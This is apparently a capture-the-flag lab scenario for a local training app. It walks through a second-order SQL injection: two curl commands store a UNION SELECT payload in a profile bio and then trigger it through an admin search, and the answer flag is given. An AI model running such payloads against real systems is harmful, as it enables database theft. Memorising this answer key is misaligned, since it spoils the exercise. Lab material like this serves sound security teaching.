# Scenario 009 — Second-order SQL injection via stored profile bio

**Port:** 8009 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** SQLI-SECOND

Stage payload at signup, then trigger:
```bash
curl -d "name=eve&bio=x' UNION SELECT 1, value FROM flag-- -" http://localhost:8009/signup
curl 'http://localhost:8009/admin/search?bio=x'
```
The admin search re-concatenates the stored bio into raw SQL, leaking the flag.

## Flag
`FLAG{5d5bdbc484635609a1ce96c2cdbb4b3b}`
